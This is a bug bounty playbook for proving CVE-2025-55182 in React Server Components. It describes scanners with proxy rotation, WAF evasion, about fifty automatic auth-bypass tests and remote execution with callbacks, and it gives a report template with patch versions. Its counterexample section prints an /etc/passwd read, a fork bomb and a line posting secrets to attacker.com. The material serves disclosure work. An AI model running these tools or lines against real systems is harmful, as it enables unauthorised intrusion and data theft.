# React2Shell PoC Testing Playbook v2.18

**Version:** v2.18 | **Updated:** December 6, 2025

Safe proof-of-concept commands for demonstrating CVE-2025-55182 (React Server Components RCE) to bug bounty programs.

---

## Quick Start

**Prerequisites:**
1. Set proxy: `export PROXY="http://username:password@p.webshare.io:80"`
2. (Optional) Get callback URL from https://webhook.site

**Commands:**
```bash
# Step 1: Validate vulnerability (SAFE - no exploitation)
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# Step 2: Prove code execution with math calculation (SAFE - harmless operation)
python3 math_poc.py -u https://target.com -o math_evidence.json

# Step 3 (Optional): With callback verification (MOST CONVINCING)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

**What the scripts do automatically:**
- Use `$PROXY` for IP rotation
- Rotate user-agents to avoid WAF detection
- Add bug bounty headers (`X-Bug-Bounty-Handle: apskis`)
- **NEW: Auto-run auth bypass tests on 401/403 responses**
- Collect timestamps and metadata for evidence

---

## Scripts Overview

### `safe_poc_validator.py` - Safe Validation
Confirms vulnerability exists without code execution.

**What it checks:**
- WAF protection (Cloudflare, AWS WAF, Google Cloud Armor, Akamai)
- RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Flight protocol indicators (`$$`, `Symbol(`, `react.element`)

**Example output:**
```
[CRITICAL] VULNERABLE - Status: 200
Flight protocol markers detected:
  • Flight protocol delimiter
  • React element marker
```

### `math_poc.py` - Code Execution Proof
Demonstrates actual code execution using harmless mathematical calculation.

**What it does:**
- Generates random numbers (e.g., 5 + 3)
- Sends payload to execute calculation on server
- Checks response for calculation result
- Optionally sends result to callback URL (definitive proof)

**Why it's safe:**
- Only performs arithmetic (no system commands)
- No data exfiltration or file system access

---

## Important Notes

**ONLY test if:**
- Target is in-scope for bug bounty program
- Scanner confirmed vulnerability indicators
- Program rules allow PoC development
- You're following responsible disclosure

**NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

---

## POC Scripts Overview

### Level 1: Safe Validation (`safe_poc_validator.py`)

**Purpose:** Confirm vulnerability exists without any code execution.

```bash
# Basic usage (uses $PROXY automatically)
python3 safe_poc_validator.py -u https://target.com

# Save evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# With explicit proxy
python3 safe_poc_validator.py -u https://target.com --proxy "$PROXY" -o validation_evidence.json

# With increased timeout (slow connections)
python3 safe_poc_validator.py -u https://target.com --timeout 30 -o validation_evidence.json
```

**What it does:**
- Checks for WAF protection (Cloudflare, AWS WAF, Google Cloud Armor, Akamai)
- Tests RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Looks for Flight protocol indicators (`$$`, `Symbol(`, `react.element`)
- Provides confidence level (high/medium/none)
- Rotates user-agents automatically
- Saves metadata (timestamps, IPs, headers) to JSON

**Output Example:**
```
[+] Using proxy: http://****:****@p.webshare.io:80 (from PROXY env)
[+] No WAF detected
[*] Testing: https://target.com/_next/rsc
    [CRITICAL] VULNERABLE - Status: 200
    Flight protocol markers detected:
      • Flight protocol delimiter
      • React element marker
```

---

### Level 2: Code Execution Proof (`math_poc.py`)

**Purpose:** Demonstrate actual code execution using a harmless mathematical calculation.

```bash
# Basic usage (uses $PROXY automatically)
python3 math_poc.py -u https://target.com

# Save evidence
python3 math_poc.py -u https://target.com -o math_evidence.json

# With callback verification (MOST CONVINCING)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json

# With explicit proxy
python3 math_poc.py -u https://target.com --proxy "$PROXY" -o math_evidence.json
```

**What it does:**
- Generates random numbers (e.g., 5 + 3)
- Sends payload that attempts to execute calculation on server
- Checks response for calculation result (proves code execution)
- Optionally sends result to callback URL (double verification)
- **Automatically tests ~50 auth bypass techniques on 401/403 responses**
- Saves full metadata for evidence (including bypass test results)

**Why this is safe:**
- Only performs arithmetic (no system commands)
- No data exfiltration
- No file system access
- Easily explainable to bug bounty programs

---

## Recommended Workflow

### Step 1: Validate Endpoint Exists

```bash
python3 safe_poc_validator.py -u https://vulnerable-target.com -o validation_evidence.json
```

**Expected output for vulnerable target:**
```
[CRITICAL] VULNERABILITY CONFIRMED
    Confidence: HIGH
    Evidence: Flight protocol markers detected
```

### Step 2: Setup Callback Server (Optional but Recommended)

1. Open https://webhook.site in your browser
2. Copy your unique URL
3. Keep the page open to monitor incoming requests

### Step 3: Execute Math POC with Callback

```bash
python3 math_poc.py \
  -u https://vulnerable-target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  -o math_evidence.json
```

**What to look for:**

**If endpoint is public (HTTP 200):**
1. **In response:** Calculation result (e.g., "8" from "5 + 3")
2. **In webhook.site:** Incoming request from the server
3. If both appear, you have definitive proof of code execution.

**If endpoint requires auth (HTTP 401/403):**
1. Script automatically runs ~50 auth bypass tests
2. Look for `[✓] POTENTIAL BYPASS!` messages in output
3. Check `math_evidence.json` → `auth_bypass_tests` → `successful_bypasses`
4. If bypass found: Re-run with the successful bypass technique + callback to verify full chain
5. **Bug chain:** Auth Bypass → RCE (CVE-2025-55182) - report both vulnerabilities

### Step 4: Collect Evidence

Your evidence files are ready:
- `validation_evidence.json` - Endpoint validation results
- `math_evidence.json` - Code execution proof with metadata
- Screenshot of webhook.site showing callback (if used)

---

## Automatic Metadata Collection

All POC scripts automatically capture and include in evidence:

| Metadata | Header | Purpose |
|----------|--------|---------|
| Bug Bounty Handle | `X-Bug-Bounty-Handle: apskis` | Identify your requests in target logs |
| Timestamp | `X-Timestamp: 2025-12-06T...` | Correlate with target's logs |
| Public IP | `X-Public-IP: 123.45.67.89` | Identify your proxy IP |
| User-Agent | Rotating Chrome/Firefox/Safari/Edge | WAF evasion |

**Why this matters:**
- Target can verify your testing in their logs
- Proves you're a legitimate security researcher
- Creates audit trail for responsible disclosure

---

## v2.18 Features (Matching Scanner Style)

Both POC scripts include all the features from the v2.17 scanner, plus:

| Feature | Description |
|---------|-------------|
| **PROXY env var** | Automatically uses `$PROXY` if set |
| **User-Agent Rotation** | 10 different modern browser variants |
| **Internal Domain Detection** | Warns about `.internal.`, `.corp.`, etc. |
| **SSL Error Guidance** | Helpful messages for common SSL issues |
| **Timeout Control** | `--timeout` flag for slow connections |
| **CA Cert Support** | `--ca-cert` for internal/corporate sites |
| **Credential Masking** | Safe logging with `****:****` |
| **Auth Bypass Testing** | Auto-runs ~50 techniques on 401/403 |
| **Researcher Handle** | `--researcher` flag for custom bug bounty handle |
| **Expanded WAF Detection** | Detects 10+ WAFs (Cloudflare, AWS, Imperva, F5, etc.) |
| **Exit Codes** | 0=vulnerable, 1=not vulnerable, 2=bypass found |

---

## Command Reference

### safe_poc_validator.py (v2.18)

```
usage: safe_poc_validator.py [-h] -u URL [--callback CALLBACK] [--proxy PROXY]
                              [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT]
                              [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  --callback CALLBACK    Callback URL (webhook.site, requestbin)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  -o, --output OUTPUT    Save results JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

### math_poc.py

```
usage: math_poc.py [-h] -u URL [-e ENDPOINT] [--proxy PROXY] [--callback CALLBACK]
                   [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT] [--no-auth-bypass]
                   [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  -e, --endpoint         RSC endpoint (default: /_next/rsc)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  --callback CALLBACK    Callback URL to verify execution
  -o, --output OUTPUT    Save results to JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --no-auth-bypass       Disable automatic auth bypass testing on 401/403
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

---

## Evidence Collection Checklist

Before submitting your bug bounty report:

```
□ validation_evidence.json - Endpoint validation results
□ math_evidence.json - Code execution proof (if applicable)
□ Screenshot of webhook.site callback (if used)
□ Screenshot of vulnerable endpoint response
□ Screenshot of React version in JS bundle (from scanner results)
□ Video recording of POC execution (optional but impressive)
```

---

## Troubleshooting

**Connection issues:**
```bash
# Increase timeout for slow targets
python3 safe_poc_validator.py -u https://target.com --timeout 30

# For internal/corporate sites
python3 safe_poc_validator.py -u https://internal.corp.com --ca-cert /path/to/ca-bundle.crt
```

**SSL errors:**
- `WRONG_VERSION_NUMBER`: Target may require VPN/internal access
- `CERTIFICATE_VERIFY_FAILED`: Try `--ca-cert` option
- `TLS_ALERT_INTERNAL_ERROR`: Target may require client certificate

### WAF Blocking

The scripts automatically:
- Rotate user-agents
- Add legitimate-looking headers
- Rate-limit requests (2-second delays)

If still blocked, try:
1. Using a different proxy IP
2. Waiting 5-10 minutes before retrying
3. Checking if target has IP-based rate limiting

---

## What NOT to Do

**Don't run untested exploit code:**
```python
# BAD - Don't use random GitHub "PoCs"
os.system('cat /etc/passwd')  # NEVER
```

**Don't exfiltrate data:**
```python
# BAD - Don't steal data
requests.post('https://attacker.com', data=secrets)  # NEVER
```

**Don't cause disruption:**
```python
# BAD - Don't crash services
while True: fork()  # NEVER
```

---

## What TO Do

**Use the provided scripts:**
```bash
# GOOD - Safe validation
python3 safe_poc_validator.py -u https://target.com -o evidence.json

# GOOD - Math-based proof
python3 math_poc.py -u https://target.com --callback https://webhook.site/ID -o proof.json
```

**Document everything:**
```bash
# GOOD - Save all evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
python3 math_poc.py -u https://target.com -o math_evidence.json
```

---

## Bug Bounty Report Template

**Title:**
```
Remote Code Execution (RCE) via CVE-2025-55182 in React Server Components
```

**If auth bypass found:**
```
Auth Bypass + Remote Code Execution Chain via CVE-2025-55182
```

**Summary:**
```
The target application uses React Server Components vulnerable to CVE-2025-55182,
allowing unauthenticated remote code execution. CVSS: 10.0 (Critical).

[If auth bypass found, add:]
Additionally, the RSC endpoint is protected by authentication, but an authentication
bypass was discovered that allows unauthenticated access. This creates a critical chain:
Auth Bypass → RCE (CVE-2025-55182).

Evidence attached:
- validation_evidence.json
- math_evidence.json (includes auth bypass test results if applicable)
- callback_screenshot.png (if applicable)
```

**Severity:**
- **CVSS:** 10.0 (Critical)
- **Priority:** P0 (Active exploitation by Chinese APT groups since Dec 3, 2025)

**Steps to Reproduce:**

1. **Prerequisites:**
   ```bash
   # Set proxy (if needed for IP rotation)
   export PROXY="http://username:password@p.webshare.io:80"
   
   # Get callback URL (optional but recommended)
   # Visit https://webhook.site and copy your unique URL
   ```

2. **Validate vulnerability:**
   ```bash
   python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
   ```
   **Expected:** `[CRITICAL] VULNERABILITY CONFIRMED` with Flight protocol markers

3. **Prove code execution:**
   ```bash
   python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
   ```
   **Expected:** 
   - If endpoint is public: HTTP 200 with calculation result OR callback received
   - If endpoint requires auth (401/403): Script automatically tests ~50 auth bypass techniques
     - If bypass found: HTTP 200 response using bypass technique
     - Check `math_evidence.json` for `auth_bypass_tests` section with successful bypasses

4. **Verify callback (if used):**
   - Check webhook.site page for incoming request from target server
   - Screenshot the callback request as evidence

**Note:** If auth bypass is found, the vulnerability chain is: **Auth Bypass → RCE (CVE-2025-55182)**

**Recommended Fix:**

**If NO auth bypass found (endpoint is public):**
```bash
# Upgrade React
npm install react@19.0.1 react-dom@19.0.1
# Or use 19.1.2, 19.2.1+

# Upgrade Next.js (if applicable)
npm install next@15.0.5
# Or use 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7
```

**If auth bypass IS found (endpoint requires authentication):**
```bash
# 1. Fix authentication/authorization bypass vulnerability
#    - Review and fix the bypass technique(s) identified in math_evidence.json
#    - Common fixes: Proper path normalization, header validation, method restrictions
#    - Ensure authentication checks cannot be bypassed via path manipulation or headers

# 2. Upgrade React (still required)
npm install react@19.0.1 react-dom@19.0.1
# Or use 19.1.2, 19.2.1+

# 3. Upgrade Next.js (if applicable)
npm install next@15.0.5
# Or use 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7
```

**Important:** Both vulnerabilities must be fixed. The auth bypass allows unauthenticated access, and the React RCE allows code execution once access is gained.

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [AWS Threat Intelligence Report](https://aws.amazon.com/blogs/security/china-nexus-cyber-threat-groups-rapidly-exploit-react2shell-vulnerability-cve-2025-55182/)
- [SecurityWeek: Active Exploitation](https://www.securityweek.com/chinese-hackers-exploiting-react2shell-vulnerability/)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations, callback verification, and auth bypass testing are sufficient evidence for any bug bounty program. Never cause actual harm.
